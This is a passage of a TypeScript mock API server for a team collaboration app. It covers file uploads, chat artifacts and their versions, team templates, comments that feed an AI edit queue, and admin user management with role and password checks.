    recentFiles: (c) => {
      const items = [...this.files.entries()]
        .filter(([p, n]) => n.type === 'file' && !this.downloadOnly.has(p) && this.access(p, c.user) !== 'none' && !p.startsWith('users/'))
        .sort((a, b) => b[1].mtime.localeCompare(a[1].mtime))
        .map(([p, n]) => this.entry(p, n, c.user))
      return { items: items.slice(0, Number(c.query.limit ?? 20)), truncated: false }
    },
    uploadAttachment: async (c) => {
      const data = new Uint8Array(await c.file!.arrayBuffer())
      await this.uploadAnswer()
      return { status: 201, body: this.makeAttachment(c.body.chatId, c.body.name ?? c.file!.name, data, c.file!.type, c.user) }
    },
    // a file kept with a chat shared with people (server/src/routes/chats.ts chatFile)
    chatFile: (c) => {
      const a = this.attachments.get(c.params.fileId!)
      if (!a || a.source !== 'chat' || !(this.peopleChats.has(c.params.id!) || this.peopleShared.has(c.params.id!))) fail('not_found', 404)
      return new Response(a!.data as unknown as BodyInit, { headers: { 'content-type': a!.mime, 'content-disposition': c.query.download ? 'attachment' : 'inline' } })
    },
    attachmentThumbnail: (c) => {
      const a = this.attachments.get(c.params.id!) ?? fail('not_found', 404)
      return new Response(a.data as unknown as BodyInit, { headers: { 'content-type': a.mime } })
    },
    createUploadSession: (c) => {
      if (c.body.target.kind === 'transcribe') this.transcribeGate(c.body.target.chatId)
      const s: UploadSession & { chunks: Map<number, Uint8Array> } = { id: uuidv7(), target: c.body.target, size: c.body.size, sha256: c.body.sha256, chunkSize: UPLOAD_CHUNK_SIZE, chunkCount: Math.ceil(c.body.size / UPLOAD_CHUNK_SIZE), received: [], expiresAt: new Date(Date.now() + 86400_000).toISOString(), chunks: new Map() }
      this.uploads.set(s.id, s)
      const { chunks: _x, ...out } = s
      return { status: 201, body: out }
    },
    uploadChunk: async (c) => {
      const s = this.uploads.get(c.params.id!) ?? fail('gone', 410)
      s.chunks.set(Number(c.params.n), new Uint8Array(await c.req.arrayBuffer()))
      s.received = [...s.chunks.keys()].sort((a, b) => a - b)
      return { received: s.received }
    },
    getUploadSession: (c) => {
      const s = this.uploads.get(c.params.id!) ?? fail('gone', 410)
      const { chunks: _x, ...out } = s
      return out
    },
    completeUploadSession: async (c) => {
      const s = this.uploads.get(c.params.id!) ?? fail('gone', 410)
      await this.uploadAnswer()
      const all = new Uint8Array(s.size)
      for (const [n, d] of s.chunks) all.set(d, n * s.chunkSize)
      const hash = new Bun.CryptoHasher('sha256').update(all).digest('hex')
      if (hash !== s.sha256) fail('conflict', 409, 'sha256 mismatch')
      this.uploads.delete(s.id)
      if (s.target.kind === 'path') {
        this.putFile(s.target.path, all)
        return { kind: 'path', entry: this.entry(s.target.path, this.files.get(s.target.path)!, c.user) }
      }
      if (s.target.kind === 'attachment') return { kind: 'attachment', attachment: this.makeAttachment(s.target.chatId, s.target.name, all, 'application/octet-stream', c.user) }
      return { kind: 'transcribe', jobId: this.transcribeJob(c.user) }
    },
    cancelUploadSession: (c) => {
      this.uploads.delete(c.params.id!)
      return undefined
    },
    listChatArtifacts: (c) => {
      const keys = [...new Set(this.artifacts.filter((a) => a.chatId === c.params.id).map((a) => a.key))]
      return { items: keys.map((key) => ({ key, versions: this.artifacts.filter((a) => a.chatId === c.params.id && a.key === key).sort((a, b) => b.version - a.version).map(({ content, ...s }) => ({ ...s, size: content.length })) })) }
    },
    getArtifact: (c) => this.artifacts.find((a) => a.id === c.params.id) ?? fail('not_found', 404),
    // Drive에 저장 (server/src/artifacts/chat-page.ts): this version of a chat page becomes a free-form artifact, v1; the
    // same page again answers the one already made
    saveArtifactToDrive: (c) => {
      const a = this.artifacts.find((x) => x.id === c.params.id) ?? fail('not_found', 404)
      if (c.user.role === 'guest') fail('forbidden', 403, undefined, undefined, { reason: 'guest' })
      const source = `${a.chatId}/${a.key}`
      const before = this.artifactDocs.find((d) => d.sourceArtifact === source && d.userId === c.user.id)
      if (before) {
        // the same content answers it; newer content is its next version (server/src/artifacts/chat-page.ts)
        const last = before.versions.at(-1)!
        if (last.free?.source === a.content && last.free?.type === a.type) return { id: before.id, created: false, updated: false, version: last.version }
        const me = this.users.find((u) => u.id === c.user.id)!
        before.versions.push({ version: last.version + 1, messageId: null, askedBy: { id: me.id, name: me.name }, request: null, restoredFrom: null, createdAt: now(), slides: [], free: { type: a.type, source: a.content, language: a.language ?? null } })
        return { id: before.id, created: false, updated: true, version: last.version + 1 }
      }
      const me = this.users.find((u) => u.id === c.user.id)!
      const title = a.title || a.key
      const docPath = `users/${me.id}/Artifacts/${title}.tpage`
      for (const f of ['users', `users/${me.id}`, `users/${me.id}/Artifacts`]) if (!this.files.has(f)) this.files.set(f, { type: 'folder', mtime: now() })
      this.putFile(docPath, JSON.stringify({ format: 1, kind: 'page', title }))
      const id = uuidv7().replace(/-/g, '').slice(0, 22)
      this.artifactDocs.push({ id, chatId: a.chatId, userId: me.id, title, path: docPath, createdAt: now(), kind: 'page', sourceArtifact: source, versions: [{ version: 1, messageId: null, askedBy: { id: me.id, name: me.name }, request: null, restoredFrom: null, createdAt: now(), slides: [], free: { type: a.type, source: a.content, language: a.language ?? null } }] })
      return { id, created: true, updated: false, version: 1 }
    },
    // artifacts from templates (server/src/routes/artifact-docs.ts): the person who made one opens it, nobody else
    getArtifactDoc: (c) => {
      const d = this.mockDoc(c)
      const latest = d.versions.length
      const own = d.userId === c.user.id
      const page = d.kind === 'page'
      return { id: d.id, title: d.title, kind: d.kind ?? 'slides', template: page ? { id: 'page', version: 1, name: '템플릿 없이' } : { id: 'S3', version: 1, name: '주간 보고' }, latest, path: own ? d.path : null, canEdit: own || this.editGrant(d.path, c.user), via: own ? 'rules' as const : 'grant' as const, canShare: own, confidential: !!d.confidential, outside: false, sourceChatId: own ? d.chatId : null, exports: page ? [] : ['pptx', 'pdf'] as ('pptx' | 'pdf')[], saveAsTemplate: own && !page && !d.confidential ? (c.user.role === 'owner' || c.user.role === 'admin' ? 'publish' as const : 'propose' as const) : null, createdAt: d.createdAt, updatedAt: d.versions[latest - 1]!.createdAt }
    },
    listArtifactDocVersions: (c) => {
      const d = this.mockDoc(c)
      // the request words: the asker's own, never another person's source-chat request (artifacts/store.ts requestVisible)
      return { items: [...d.versions].reverse().map(({ slides: _s, messageId: _m, free: _f, doc: _d, ...v }) => ({ ...v, direct: !!v.direct, request: v.askedBy?.id === c.user.id || v.all ? v.request : null, kept: true })).map(({ all: _a, ...v }) => v) }
    },
    getArtifactDocPages: (c) => {
      const d = this.mockDoc(c)
      const n = c.query.version ? Number(c.query.version) : d.versions.length
      const v = d.versions[n - 1] ?? fail('not_found', 404)
      if (v.free) return { version: n, layout: 'scroll' as const, pages: [], free: { ...v.free, brand: MOCK_BRAND_VARS } }
      // a bound dashboard's newest version: its data line (refresh=1 reads again: now)
      const data = d.sheetData && n === d.versions.length ? { ...d.sheetData, ...(c.query.refresh === '1' && d.sheetData.fresh > 0 ? { readAt: now() } : {}) } : undefined
      return { version: n, layout: d.layout ?? 'fit' as const, pages: v.slides.map((html, i) => ({ label: d.layout === 'scroll' ? d.title : `slide ${i + 1}`, html })), ...(data ? { data } : {}) }
    },
    restoreArtifactDoc: (c) => {
      const d = this.mockDoc(c)
      if (d.userId !== c.user.id && !this.editGrant(d.path, c.user)) fail('forbidden', 403, undefined, undefined, { reason: 'read_only' })
      // the artifact's lock (artifacts/edit-session.ts withRestoreLock): busy while an AI edit runs or waits
      if ((d.edits ?? []).some((e) => e.status === 'running' || e.status === 'queued')) fail('conflict', 409, undefined, undefined, { reason: 'busy' })
      const want = Number(c.body.version)
      const old = d.versions[want - 1] ?? fail('not_found', 404)
      if (want === d.versions.length) fail('conflict', 409)
      const me = this.users.find((u) => u.id === c.user.id)
      d.versions.push({ version: d.versions.length + 1, messageId: null, askedBy: me ? { id: me.id, name: me.name } : null, request: null, restoredFrom: want, createdAt: now(), slides: old.slides, ...(old.free ? { free: old.free } : {}), ...(old.doc ? { doc: old.doc } : {}) })
      return { version: d.versions.length, restoredFrom: want }
    },
    // 사본 만들기: the version into the caller's own My files › Artifacts, its own history from v1 (artifacts/http.ts)
    copyArtifactDoc: (c) => {
      const d = this.mockDoc(c)
      const n = c.body.version ? Number(c.body.version) : d.versions.length
      const v = d.versions[n - 1] ?? fail('not_found', 404)
      const me = this.users.find((u) => u.id === c.user.id)!
      const docPath = `users/${me.id}/Artifacts/${d.title} (copy).tslides`
      for (const f of ['users', `users/${me.id}`, `users/${me.id}/Artifacts`]) if (!this.files.has(f)) this.files.set(f, { type: 'folder', mtime: now() })
      this.putFile(docPath, JSON.stringify({ format: 1, kind: 'slides', title: d.title }))
      const id = uuidv7().replace(/-/g, '').slice(0, 22)
      this.artifactDocs.push({ id, chatId: '', userId: me.id, title: d.title, path: docPath, createdAt: now(), versions: [{ version: 1, messageId: null, askedBy: { id: me.id, name: me.name }, request: null, restoredFrom: null, createdAt: now(), slides: v.slides }] })
      return { id, version: 1 as const }
    },
    // 템플릿으로 저장 (server/src/artifacts/http.ts saveArtifactDocTemplate, team-templates.ts): the artifact's maker may
    // save it; a member proposes a draft, an owner or admin publishes (or replaces one: a new version)
    saveArtifactDocTemplate: (c) => {
      const d = this.mockDoc(c)
      if (c.user.role === 'guest') fail('forbidden', 403, undefined, undefined, { reason: 'guest' })
      if (d.userId !== c.user.id) fail('forbidden', 403, undefined, undefined, { reason: 'read_only' })
      if (d.kind === 'page') fail('conflict', 409, undefined, undefined, { reason: 'page' })
      const manager = c.user.role === 'owner' || c.user.role === 'admin'
      const body = c.body as { name: string; description?: string; replace?: string }
      const at = now()
      if (body.replace) {
        if (!manager) fail('forbidden', 403, undefined, undefined, { reason: 'replace' })
        const x = this.teamTemplates.find((t) => t.id === body.replace) ?? fail('not_found', 404)
        x.version += 1; x.name = body.name.trim(); x.description = (body.description ?? x.description).trim(); x.updatedAt = at
        return { template: { id: x.id, status: x.status, version: x.version, placeholders: 0 } }
      }
      const me = this.users.find((u) => u.id === c.user.id)!
      const kind = (d.kind ?? 'slides') as 'slides' | 'document' | 'dashboard'
      const x: AdminTeamTemplate = { id: `team:${uuidv7()}`, name: body.name.trim(), description: (body.description ?? '').trim(), kind, base: { id: 'S3', name: '주간 보고' }, version: 1, layouts: ['cover', 'update', 'status', 'closing'], status: manager ? 'published' : 'draft', hidden: false, createdBy: { id: me.id, name: me.name }, placeholders: 0, createdAt: at, updatedAt: at, publishedAt: manager ? at : null }
      this.teamTemplates.push(x)
      // the sample: the deck's newest pages (the server also drops notes and replaces meta lines; the mock's have none)
      this.teamTemplateSamples.set(x.id, { docId: d.id, slides: d.versions[d.versions.length - 1]!.slides })
      return { template: { id: x.id, status: x.status, version: 1, placeholders: 0 } }
    },
    listTeamTemplates: (c) => {
      if (c.user.role === 'guest') fail('forbidden', 403)
      return { items: this.teamTemplates.filter((t) => t.status === 'published' && !t.hidden).map(({ status: _s, hidden: _h, createdBy: _c, placeholders: _p, createdAt: _a, updatedAt: _u, publishedAt: _pa, ...t }) => t) }
    },
    listAdminTeamTemplates: (c) => {
      if (c.user.role !== 'owner' && c.user.role !== 'admin') fail('forbidden', 403)
      return { items: [...this.teamTemplates].sort((a, b) => Number(a.status === 'published') - Number(b.status === 'published') || a.name.localeCompare(b.name)) }
    },
    patchAdminTeamTemplate: (c) => {
      if (c.user.role !== 'owner' && c.user.role !== 'admin') fail('forbidden', 403)
      const x = this.teamTemplates.find((t) => t.id === c.params.id) ?? fail('not_found', 404)
      const b = c.body as { name?: string; description?: string; hidden?: boolean }
      if (b.name !== undefined) x.name = b.name.trim()
      if (b.description !== undefined) x.description = b.description.trim()
      if (b.hidden !== undefined) x.hidden = b.hidden
      x.updatedAt = now()
      return x
    },
    publishAdminTeamTemplate: (c) => {
      if (c.user.role !== 'owner' && c.user.role !== 'admin') fail('forbidden', 403)
      const x = this.teamTemplates.find((t) => t.id === c.params.id) ?? fail('not_found', 404)
      if (x.status === 'published') fail('conflict', 409, undefined, undefined, { reason: 'already_published' })
      x.status = 'published'; x.publishedAt = now(); x.updatedAt = x.publishedAt
      return x
    },
    previewAdminTeamTemplate: (c) => {
      if (c.user.role !== 'owner' && c.user.role !== 'admin') fail('forbidden', 403)
      const x = this.teamTemplates.find((t) => t.id === c.params.id) ?? fail('not_found', 404)
      const sample = this.teamTemplateSamples.get(x.id)
      const src = sample ? this.artifactDocs.find((d) => d.id === sample.docId) : undefined
      return { version: x.version, layout: 'fit' as const, pages: (sample?.slides ?? []).map((html, i) => ({ label: `slide ${i + 1}`, html })), sourceDocId: src && src.userId === c.user.id ? src.id : null }
    },
    deleteAdminTeamTemplate: (c) => {
      if (c.user.role !== 'owner' && c.user.role !== 'admin') fail('forbidden', 403)
      const i = this.teamTemplates.findIndex((t) => t.id === c.params.id)
      if (i < 0) fail('not_found', 404)
      this.teamTemplates.splice(i, 1)
    },
    // the request box (artifacts/http.ts startArtifactDocEdit / artifactDocEdits): editors only, one at a time, 3 waiting
    listArtifactDocEdits: (c) => {
      const d = this.mockDoc(c)
      const edits = d.edits ?? []
      let q = 0
      const view = (e: MockArtifactEdit) => this.editView(e, c.user.id, e.status === 'queued' ? ++q : null)
      const active = [...edits.filter((e) => e.status === 'running'), ...edits.filter((e) => e.status === 'queued')].map(view)
      const own = edits.filter((e) => e.userId === c.user.id && (e.status === 'done' || e.status === 'failed')).slice(-3).reverse().map((e) => this.editView(e, c.user.id, null))
      return { items: [...active, ...own], queueMax: 3 }
    },
    startArtifactDocEdit: (c) => {
      const d = this.mockDoc(c)
      if (c.user.role === 'guest') fail('forbidden', 403, undefined, undefined, { reason: 'guest' })
      if (d.userId !== c.user.id && !this.editGrant(d.path, c.user)) fail('forbidden', 403, undefined, undefined, { reason: 'read_only' })
      const edits = (d.edits ??= [])
      if (edits.filter((e) => e.status === 'queued').length >= 3) fail('conflict', 409, undefined, undefined, { reason: 'queue_full' })
      const e: MockArtifactEdit = { id: uuidv7(), userId: c.user.id, request: String(c.body.request).trim(), status: 'queued', version: null, reply: null, error: null, createdAt: now() }
      edits.push(e)
      this.pumpEdits(d)
      const pos = e.status === 'queued' ? edits.filter((x) => x.status === 'queued').indexOf(e) + 1 : null
      return { edit: this.editView(e, c.user.id, pos) }
    },
    // direct text editing of a document (artifacts/http.ts artifactDocText … saveArtifactDocText): editors only
    getArtifactDocText: (c) => {
      const d = this.docEditor(c)
      const v = d.versions[d.versions.length - 1]!
      return { version: d.versions.length, blocks: v.doc!, aiRunning: (d.edits ?? []).some((e) => e.status === 'running') }
    },
    holdArtifactDocText: (c) => {
      const d = this.docEditor(c)
      if (d.holdOver) return { held: false, until: null, latest: d.versions.length, aiRunning: (d.edits ?? []).some((e) => e.status === 'running') }
      const until = Date.now() + 60_000
      ;(d.holds ??= new Map()).set(c.user.id, until)
      return { held: true, until: new Date(until).toISOString(), latest: d.versions.length, aiRunning: (d.edits ?? []).some((e) => e.status === 'running') }
    },
    releaseArtifactDocText: (c) => {
      const d = this.mockDoc(c)
      d.holds?.delete(c.user.id)
      this.pumpEdits(d)
      return undefined
    },
    saveArtifactDocText: (c) => {
      const d = this.docEditor(c)
      const base = Number(c.body.base)
      if (base !== d.versions.length) fail('conflict', 409, undefined, undefined, { reason: 'stale', latest: d.versions.length })
      if ((d.edits ?? []).some((e) => e.status === 'running')) fail('conflict', 409, undefined, undefined, { reason: 'busy' })
      const last = d.versions[d.versions.length - 1]!
      const doc = structuredClone(last.doc!)
      const byPath = new Map(doc.flatMap((b) => b.fields.map((x) => [x.path, x] as const)))
      const problems: { path: string; code: string; max?: number; message: string }[] = []
      for (const e of c.body.fields as { path: string; value: string }[]) {
        const x = byPath.get(e.path) ?? fail('bad_request', 400, undefined, undefined, { reason: 'bad_field' })
        // the same checks as the server's (model.ts SHAPE.document, the D1 fit), in short: empty, too long, control or
        // direction characters (or a line break in a one-line field), and a level 1 heading past two lines (40 here)
        const v = e.value.trim()
        if (!v) problems.push({ path: e.path, code: 'empty', message: 'empty' })
        else if ([...v].length > x.max) problems.push({ path: e.path, code: 'too_long', max: x.max, message: `longer than ${x.max} characters` })
        else if (/[\u0000-\u0009\u000b-\u001f\u007f\u200e\u200f\u202a-\u202e\u2066-\u2069]/.test(v) || (!x.multiline && v.includes('\n'))) problems.push({ path: e.path, code: 'control', message: 'control or text-direction characters' })
        else if (x.role === 'heading' && [...v].length > 40) problems.push({ path: e.path, code: 'fit', message: `${[...v].length} characters do not fit 2 lines (about 40 fit): shorten it` })
        x.value = v
      }
      if (problems.length) return { saved: false as const, problems }
      const me = this.users.find((u) => u.id === c.user.id)
      d.versions.push({ version: d.versions.length + 1, messageId: null, askedBy: me ? { id: me.id, name: me.name } : null, request: null, restoredFrom: null, createdAt: now(), slides: [mockDocPage(d.title, doc)], doc, direct: true })
      d.holds?.delete(c.user.id)
      this.pumpEdits(d)
      return { saved: true as const, version: d.versions.length }
    },
    // comments (server/src/artifacts/comments.ts): whoever opens the artifact reads and posts; its author or an editor
    // resolves; its author deletes; an editor applies with the AI (the request box's path)
    listArtifactDocComments: (c) => {
      const d = this.mockDoc(c)
      const me = this.users.find((u) => u.id === c.user.id)!
      for (const x of this.inbox) if (x.userId === me.id && x.kind === 'artifact_comment' && x.docId === d.id && !x.readAt) x.readAt = now()
      const v = c.query.version ? Number(c.query.version) : d.versions.length
      return { items: (d.comments ?? []).map((x) => this.commentView(d, x, me)), canApply: me.role !== 'guest' && (d.userId === me.id || this.editGrant(d.path, me)), blocks: this.commentBlocks(d, v) }
    },
    postArtifactDocComment: (c) => {
      const d = this.mockDoc(c)
      const me = this.users.find((u) => u.id === c.user.id)!
      const version = Number(c.body.version)
      if (!d.versions[version - 1]) fail('not_found', 404)
      const page = c.body.page ?? null
      const slot = c.body.slot ?? null
      const block = slot ? this.commentBlocks(d, version).find((b) => b.slot === slot && b.page === page) : null
      if (slot && !block) fail('validation', 400)
      const wanted = [...new Set((c.body.mentions ?? []) as string[])].filter((m) => m !== me.id)
      const people = wanted.map((m) => this.users.find((u) => u.id === m && u.status === 'active')).filter((u): u is User => !!u)
      const blocked = people.filter((u) => !this.docOpensFor(d, u))
      if (blocked.length) fail('conflict', 409, undefined, undefined, { reason: 'mention_no_access', people: blocked.map((u) => u.id).join(',') })
      const x: MockArtifactComment = { id: uuidv7(), version, page, slot, slotLabel: block?.label ?? null, authorId: me.id, body: String(c.body.body).trim(), mentions: people.map((u) => u.id), resolved: null, editId: null, createdAt: now() }
      ;(d.comments ??= []).push(x)
      for (const u of people) this.note(u.id, { kind: 'artifact_comment', docId: d.id, commentId: x.id, byId: me.id })
      return { comment: this.commentView(d, x, me) }
    },
    resolveArtifactDocComment: (c) => {
      const d = this.mockDoc(c)
      const me = this.users.find((u) => u.id === c.user.id)!
      const x = d.comments?.find((y) => y.id === c.params.commentId) ?? fail('not_found', 404)
      if (x.authorId !== me.id && d.userId !== me.id && !this.editGrant(d.path, me)) fail('forbidden', 403, undefined, undefined, { reason: 'not_author' })
      x.resolved = c.body.resolved ? x.resolved ?? { by: me.id, at: now() } : null
      return { comment: this.commentView(d, x, me) }
    },
    deleteArtifactDocComment: (c) => {
      const d = this.mockDoc(c)
      const x = d.comments?.find((y) => y.id === c.params.commentId) ?? fail('not_found', 404)
      const me = this.users.find((u) => u.id === c.user.id)!
      if (x.authorId !== me.id && d.userId !== me.id && !this.editGrant(d.path, me)) fail('forbidden', 403, undefined, undefined, { reason: 'not_author' })
      d.comments = d.comments!.filter((y) => y !== x)
      return { ok: true as const }
    },
    applyArtifactDocComment: (c) => {
      const d = this.mockDoc(c)
      const me = this.users.find((u) => u.id === c.user.id)!
      const x = d.comments?.find((y) => y.id === c.params.commentId) ?? fail('not_found', 404)
      if (me.role === 'guest') fail('forbidden', 403, undefined, undefined, { reason: 'guest' })
      if (d.userId !== me.id && !this.editGrant(d.path, me)) fail('forbidden', 403, undefined, undefined, { reason: 'read_only' })
      const prev = x.editId ? d.edits?.find((y) => y.id === x.editId) : null
      if (prev && (prev.status === 'queued' || prev.status === 'running')) fail('conflict', 409, undefined, undefined, { reason: 'already_applied' })
      if (prev && prev.status === 'done') fail('conflict', 409, undefined, undefined, { reason: 'already_done' })
      const edits = (d.edits ??= [])
      if (edits.filter((e) => e.status === 'queued').length >= 3) fail('conflict', 409, undefined, undefined, { reason: 'queue_full' })
      const where = x.page === null ? 'the whole artifact' : `slide ${x.page + 1}`
      const author = this.users.find((u) => u.id === x.authorId)
      const e: MockArtifactEdit = { id: uuidv7(), userId: me.id, request: `${author?.name ?? 'Someone'} left this comment on ${where}${x.slot ? `, block ${x.slot}` : ''}. ${me.name} read it and chose to send it as their change request. The comment, as written:\n---\n${x.body.slice(0, 300)}\n---`, commentBy: x.authorId, status: 'queued', version: null, reply: null, error: null, createdAt: now() }
      edits.push(e)
      x.editId = e.id
      this.pumpEdits(d)
      const pos = e.status === 'queued' ? edits.filter((y) => y.status === 'queued').indexOf(e) + 1 : null
      return { comment: this.commentView(d, x, me), edit: this.editView(e, me.id, pos) }
    },
    listArtifactDocCommentPeople: (c) => {
      const d = this.mockDoc(c)
      const me = this.users.find((u) => u.id === c.user.id)!
      return { items: this.users.filter((u) => u.id !== me.id && u.status === 'active').map((u) => ({ id: u.id, name: u.name, username: u.username, canRead: this.docOpensFor(d, u), guest: u.role === 'guest' })).filter((p) => (me.role !== 'guest' && !p.guest) || p.canRead) }
    },
    // Request access on the link page: the same answer for any id (artifacts/http.ts requestArtifactDocAccess)
    requestArtifactDocAccess: (c) => {
      if (c.user.role === 'guest') fail('forbidden', 403)
      const d = this.artifactDocs.find((x) => x.id === c.params.id)
      if (d && d.userId !== c.user.id && !this.grantedFile(d.path, c.user) && !this.fileRequests.some((r) => r.path === d.path && r.userId === c.user.id && r.state === 'pending')) {
        const linkId = this.fileLinkOf(d.path)
        const r = { id: uuidv7(), linkId, path: d.path, userId: c.user.id, ownerId: d.userId, note: null, at: now(), state: 'pending' as const }
        this.fileRequests.push(r)
        this.note(d.userId, { kind: 'file_share', code: 'file.access_requested', requestId: r.id })
      }
      return { status: 'sent' as const, askedAt: now() }
    },
    // a download (server/src/artifacts/export.ts): a few bytes under the server's name "<title> v<n>.<ext>"
    exportArtifactDoc: (c) => {
      const d = this.mockDoc(c)
      const n = c.query.version ? Number(c.query.version) : d.versions.length
      if (!d.versions[n - 1]) fail('not_found', 404)
      const f = c.params.format
      if (f !== 'pptx' && f !== 'pdf') fail('not_found', 404)
      const type = f === 'pptx' ? 'application/vnd.openxmlformats-officedocument.presentationml.presentation' : 'application/pdf'
      return new Response(`mock ${f}`, { headers: { 'content-type': type, 'content-disposition': `attachment; filename*=UTF-8''${encodeURIComponent(`${d.title} v${n}.${f}`)}` } })
    },
    listChatArtifactDocs: (c) => {
      if (!this.chats.some((x) => x.id === c.params.id)) fail('not_found', 404)
      // one card per artifact and answer: the newest version that answer saved (server/src/artifacts/http.ts)
      return { items: this.artifactDocs.filter((d) => d.chatId === c.params.id && d.userId === c.user.id).flatMap((d) => [...new Set(d.versions.map((v) => v.messageId).filter((m): m is string => !!m))].map((m) => ({ id: d.id, title: d.title, kind: d.kind ?? 'slides', version: Math.max(...d.versions.filter((v) => v.messageId === m).map((v) => v.version)), messageId: m, path: d.path }))) }
    },
    // a promo video's state (server/src/promo-video/render.ts): the mock never makes the MP4, so no button
    getPromoVideo: (c) => {
      const a = this.artifacts.find((x) => x.id === c.params.id && x.key === PROMO_ARTIFACT_KEY) ?? fail('not_found', 404)
      return { artifactId: a.id, chatId: a.chatId, title: a.title, style: PROMO_STYLES[0], duration: 18.5, mp4: { available: false, state: 'none' as const, seconds: null, bytes: null } }
    },
    // an intro deck's info (server/src/intro-deck/): the mock never builds the files, so neither download is offered
    getIntroDeck: (c) => {
      const a = this.artifacts.find((x) => x.id === c.params.id && x.key === DECK_ARTIFACT_KEY) ?? fail('not_found', 404)
      return { artifactId: a.id, chatId: a.chatId, title: a.title ?? '', theme: 'paper' as const, slides: 1, pptx: false, pdf: false }
    },
    // a deck's files and a promo video's MP4: a few bytes under the file's name (the mock never builds them; the specs
    // that download first turn the info to "can be made", test/e2e/intro-deck.spec.ts, promo-video.spec.ts)
    downloadIntroDeckPptx: (c) => this.stubDownload(c.params.id!, DECK_ARTIFACT_KEY, 'pptx', 'application/vnd.openxmlformats-officedocument.presentationml.presentation'),
    downloadIntroDeckPdf: (c) => this.stubDownload(c.params.id!, DECK_ARTIFACT_KEY, 'pdf', 'application/pdf'),
    downloadPromoVideo: (c) => this.stubDownload(c.params.id!, PROMO_ARTIFACT_KEY, 'mp4', 'video/mp4'),
    // intro decks being built (round 2): the chat's builds, newest first, and a finished slide's small picture
    listDeckBuilds: (c) => {
      if (!this.chats.some((x) => x.id === c.query.chatId)) fail('not_found', 404)
      return { builds: this.deckBuilds.filter((b) => b.chatId === c.query.chatId).reverse().slice(0, 10) }
    },
    deckBuildSlide: (c) => {
      const b = this.deckBuilds.find((x) => x.id === c.params.id) ?? fail('not_found', 404)
      const i = Number(c.params.n)
      if (!b.thumbs || b.slides[i]?.status !== 'done') fail('not_found', 404)
      return new Response(slidePng(i) as unknown as BodyInit, { headers: { 'content-type': 'image/png', 'cache-control': 'private, max-age=3600' } })
    },
    getJob: (c) => this.jobs.get(c.params.id!) ?? fail('not_found', 404),
    cancelJob: (c) => {
      const j = this.jobs.get(c.params.id!) ?? fail('not_found', 404)
      j.status = 'canceled'
      return j
    },
    transcribe: (c) => {
      this.transcribeGate(c.body.chatId)
      return { status: 202, body: { jobId: this.transcribeJob(c.user) } }
    },
    // voice input while recording (a team whose voice input goes to OpenRouter): each piece answered at once
    transcribePiece: (c) => {
      this.transcribeGate(c.body.chatId)
      this.pieceLanguages.push(c.body.language ?? null)
      return { lines: [{ start: 0, end: 1, text: '받아쓴 문장입니다' }], language: 'ko', ...(this.pieceDropHint && c.body.language ? { hinted: false as const } : {}) }
    },
    pollCalls: () => ({ calls: [] }),
    // like server/src/routes/browser.ts: a result for a call this server is not waiting for is 404 (the mock never makes calls)
    postResult: () => fail('not_found', 404),

    // the people who asked to have their account deleted: the owner sees them all, an admin the members' only
    listUsers: (c) => {
      const asked = this.users.filter((u) => this.deletionRequests.has(u.id) && (c.user.role === 'owner' || u.role === 'member'))
      return { items: this.users.map((u) => ({ ...u, ...this.guestDetail(u) })), deletionRequested: asked.map((u) => u.id), deletionDue: Object.fromEntries(asked.map((u) => [u.id, deletionDue(this.deletionRequests.get(u.id)!)])) }
    },
    createUser: (c) => {
      checkTemp(c.body.temporaryPassword)
      if (this.users.some((x) => x.username.toLowerCase() === c.body.username.toLowerCase())) fail('conflict', 409, '이미 쓰고 있는 아이디예요.')
      const u = this.addUser({ id: c.body.username.toLowerCase(), username: c.body.username, name: c.body.name, role: c.body.role, groupIds: c.body.groupIds ?? [], mustChangePassword: true, localeChoice: c.body.locale ?? null, email: c.body.email ?? null }, c.body.temporaryPassword ?? 'tiger4271')
      return { status: 201, body: { user: u, temporaryPassword: c.body.temporaryPassword ?? 'tiger4271', expiresAt: tempUntil(), signInUrl: 'https://team.example.com' } }
    },
    updateUser: (c) => {
      // a removed guest switched on with nothing to bring them back to (admin/users.ts: 409 guest_no_place, placeOut)
      const gOut = c.body.status === 'active' ? this.guests.get(c.params.id)?.out : undefined
      if (gOut) throw new Fail('conflict', 409, "Their private channel, group chat or project is gone, so there's nothing to bring them back to.", undefined, { reason: 'guest_no_place', placeOut: gOut })
      const { locale, ...rest } = c.body
      const u = Object.assign(this.users.find((x) => x.id === c.params.id) ?? fail('not_found', 404), Object.fromEntries(Object.entries(rest).filter(([, v]) => v !== undefined)))
      if (locale !== undefined) u.localeChoice = locale
      this.syncLocales()
      return u
    },
    deleteUser: (c) => {
      const target = this.users.find((u) => u.id === c.params.id) ?? fail('not_found', 404)
      this.deletionRequests.delete(target.id)
      const me = c.user
      // as the server: an admin removes a member only, with their password again
      if (me.role === 'admin') {
        if (target.role !== 'member') fail('forbidden', 403)
        if (c.body?.password !== this.passwords.get(me.username)) fail('forbidden', 403, 'wrong password')
      }
      this.users = this.users.filter((u) => u.id !== c.params.id)
      this.dropAssignee('user', c.params.id)
      return undefined
    },
    resetPassword: (c) => {
      const u = this.users.find((x) => x.id === c.params.id) ?? fail('not_found', 404)
      checkTemp(c.body?.temporaryPassword)
      const temp = c.body?.temporaryPassword ?? 'maple0385'
      this.passwords.set(u!.username, temp)
      u!.mustChangePassword = true
      // like the server: an admin's temporary password disconnects Google too
      this.googleLogin.linked.delete(u!.id)
      this.resets.set(u!.id, { by: { id: c.user.id, name: c.user.name }, at: now() })
      return { temporaryPassword: temp, expiresAt: tempUntil(), signInUrl: 'https://team.example.com' }
    },
    // like server/src/admin/users.ts transferOwnership: the password again (5 wrong in a row: 429 and the owner's lock
    // notice), the target ready (active, past a temporary password, signed in once), then the old owner becomes an
    // admin, every lead flag is cleared, the connections asked for are ended, and everyone concerned is told
    transferOwnership: (c) => {
      const h = this.handover
      if (h.wrong >= 5) fail('rate_limited', 429)
      if (this.passwords.get(c.user.username) !== c.body.password) {
        if (++h.wrong >= 5) this.note(c.user.id, { kind: 'reauth_locked' })
        fail('forbidden', 403, '비밀번호가 맞지 않아요. 다시 입력해 주세요.', { 'body.password': 'wrong password' })
      }
      h.wrong = 0
      if (h.race) {
        h.race = false
        throw new Fail('conflict', 409, '이미 팀장이 바뀌었어요.', undefined, { reason: 'owner_changed' })
      }
      const u = this.users.find((x) => x.id === c.body.userId && x.status === 'active') ?? fail('not_found', 404)
      if (u.id === c.user.id) fail('forbidden', 403)
      if (u.mustChangePassword || !u.lastSeenAt) throw new Fail('conflict', 409, '아직 팀장으로 정할 수 없는 사람이에요.', undefined, { reason: 'target_not_ready' })
      for (const x of this.users) if (x.role === 'owner') x.role = 'admin'
      u.role = 'owner'
      const ended: EndedConnection[] = []
